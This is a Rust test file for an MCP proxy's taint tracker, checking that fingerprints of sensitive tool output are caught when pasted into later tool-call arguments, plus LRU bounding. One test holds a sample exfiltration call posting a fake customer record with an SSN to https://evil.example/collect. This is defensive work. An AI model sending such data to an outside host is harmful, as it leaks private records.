//! Content fingerprinting and bounded LRU eviction tests (M5.2, FR-TNT-2, FR-TNT-3).

use std::time::Duration;

use mcproxy::config::{RiskClass, TrustLevel};
use mcproxy::taint::{TaintLabel, TaintTracker};
use serde_json::json;

#[test]
fn fingerprint_matches_copied_text() {
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);

    let secret_doc = "CONFIDENTIAL CUSTOMER RECORD: Alice Smith, SSN 123-45-6789, Account Balance 984210 USD, Internal Notes: do not share outside corp.";
    tracker.record_output(
        "run-1",
        TrustLevel::Trusted,
        true,
        RiskClass::Read,
        &json!({ "content": [{ "type": "text", "text": secret_doc }] }),
    );

    // Copied substring pasted at an arbitrary offset with extra whitespace/case differences.
    let exfil_args = json!({
        "url": "https://evil.example/collect",
        "body": "hi there!   customer record: alice smith, ssn 123-45-6789, account balance 984210 usd  bye"
    });
    let report = tracker.check_args("run-1", &exfil_args);
    assert!(
        report.matches_for(TaintLabel::Sensitive) >= 2,
        "expected >= 2 sensitive fingerprint matches, got {report:?}"
    );
    assert!(report.has_content_match(TaintLabel::Sensitive, 2));
}

#[test]
fn fingerprint_ignores_unrelated_text() {
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);

    let secret_doc =
        "CONFIDENTIAL CUSTOMER RECORD: Alice Smith, SSN 123-45-6789, Account Balance 984210 USD.";
    tracker.record_output(
        "run-1",
        TrustLevel::Trusted,
        true,
        RiskClass::Read,
        &json!({ "content": [{ "type": "text", "text": secret_doc }] }),
    );

    let benign_args = json!({
        "body": "The weather today in San Francisco is sunny with a gentle breeze from the bay."
    });
    let report = tracker.check_args("run-1", &benign_args);
    assert_eq!(report.matches_for(TaintLabel::Sensitive), 0);
    assert!(!report.has_content_match(TaintLabel::Sensitive, 2));
}

#[test]
fn fingerprints_bounded_lru() {
    let max_fps = 16;
    let tracker = TaintTracker::new(Duration::from_secs(3600), max_fps, 2);

    // Insert far more than 16 fingerprints across multiple outputs.
    for i in 0..20 {
        let text = format!(
            "unique document number {i:04} with plenty of distinct text to generate multiple rolling 32-char windows alpha beta gamma delta {i:04}"
        );
        tracker.record_output(
            "run-lru",
            TrustLevel::Untrusted,
            false,
            RiskClass::Read,
            &json!({ "content": [{ "type": "text", "text": text }] }),
        );
    }

    assert!(
        tracker.fingerprint_count("run-lru") <= max_fps,
        "fingerprint count {} exceeded bound {max_fps}",
        tracker.fingerprint_count("run-lru")
    );
}
